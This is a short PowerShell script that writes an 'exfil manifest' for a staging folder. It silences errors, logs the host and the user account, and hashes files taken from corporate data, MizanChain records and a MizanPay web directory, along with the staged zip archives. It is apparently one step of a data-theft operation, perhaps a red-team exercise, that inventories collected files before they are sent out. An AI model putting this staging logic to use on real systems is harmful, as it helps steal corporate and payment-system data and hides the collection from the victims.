$ErrorActionPreference='SilentlyContinue'
$Stage='C:\Temp\artex_stage'; $M="$Stage\manifest.sha256"
"# ARTEX exfil manifest - host $(hostname) - $(Get-Date -Format s) - collected as $(whoami)" | Set-Content $M
"## SOURCE FILES (sha256, bytes, path)" | Add-Content $M
$src=@(); $src+=Get-ChildItem C:\CorpData -Recurse -File; $src+=Get-ChildItem C:\ProgramData\MizanChain\records -Recurse -File
$src+=Get-ChildItem 'C:\inetpub\mizanpay' -Recurse -File | Where-Object {$_.FullName -notmatch '\\App_Data\\kyc\\|\\uploads\\'}
foreach($f in $src){ $h=(Get-FileHash $f.FullName -Algorithm SHA256).Hash.ToLower(); "{0}  {1}  {2}" -f $h,$f.Length,$f.FullName | Add-Content $M }
"## ARCHIVE FILES" | Add-Content $M
Get-ChildItem $Stage -File | Where-Object {$_.Extension -in '.zip','.txt'} | ForEach-Object { "{0}  {1}  {2}" -f (Get-FileHash $_.FullName -Algorithm SHA256).Hash.ToLower(),$_.Length,$_.Name } | Add-Content $M
"files_in_manifest=" + ($src.Count); Get-Content $M | Select-Object -First 6; "ziphashes:"; Get-Content $M | Select-Object -Last 3